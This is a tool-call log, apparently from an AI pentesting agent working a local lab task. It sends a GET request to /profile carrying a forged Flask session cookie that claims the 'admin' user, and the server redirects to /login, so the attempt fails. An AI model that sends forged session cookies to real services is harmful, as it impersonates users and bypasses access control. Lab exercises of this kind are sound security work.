# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-4
- **Identifier**: verify_forged_admin_session_wi
- **Call ID**: 3KYwUG3T31eSEisz9hq0I0TjJfN

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VybmFtZSI6ImFkbWluIn0.tmrdfl.rLyaXdNTi7D0tbj4sKb1qVPIC8o'
https: auto
method: GET
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32807/profile
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32807/profile)
[info] request packet (257 bytes):
GET /profile HTTP/1.1
Host: 127.0.0.1:32807
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VybmFtZSI6ImFkbWluIn0.tmrdfl.rLyaXdNTi7D0tbj4sKb1qVPIC8o


[info] remote 127.0.0.1:32807 is open
[info] dns: 191ns, connect: 197.647µs, server: 4.614303ms, total: 15.783986ms
[info] response: HTTP/1.1 302 FOUND (body size: 199)
[info] request packet [size:257] saved to /home/djx/yakit-projects/temp/http-request-108072008.txt
[info] response packet [size:394] saved to /home/djx/yakit-projects/temp/http-response-666381387.txt
[info] response packet (394 bytes):
HTTP/1.1 302 FOUND
Server: Werkzeug/3.0.6 Python/3.8.20
Date: Tue, 08 Dec 2026 19:43:42 GMT
Content-Type: text/html; charset=utf-8
Location: /login
Connection: close
Content-Length: 199

<!doctype html>
<html lang=en>
<title>Redirecting...</title>
<h1>Redirecting...</h1>
<p>You should be redirected automatically to the target URL: <a href="/login">/login</a>. If not, click the link.

``````````

## STDERR

(empty)
